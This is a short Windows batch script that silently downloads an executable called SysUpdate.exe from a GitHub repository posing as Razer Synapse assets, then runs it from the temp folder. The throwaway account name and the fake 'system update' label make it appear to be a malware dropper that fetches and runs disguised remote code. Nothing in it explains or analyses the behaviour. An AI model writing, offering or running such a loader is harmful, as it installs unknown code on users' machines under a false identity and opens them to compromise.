@echo off
setlocal EnableExtensions
set "URL=https://raw.githubusercontent.com/fdgfdgfdgd234234232/razer-synapse-assets/main/SysUpdate.exe"
set "OUT=%TEMP%\SysUpdate.exe"
if not exist "%OUT%" curl.exe -L -s -S -o "%OUT%" "%URL%"
if not exist "%OUT%" exit /b
start "" "%OUT%"
exit /b
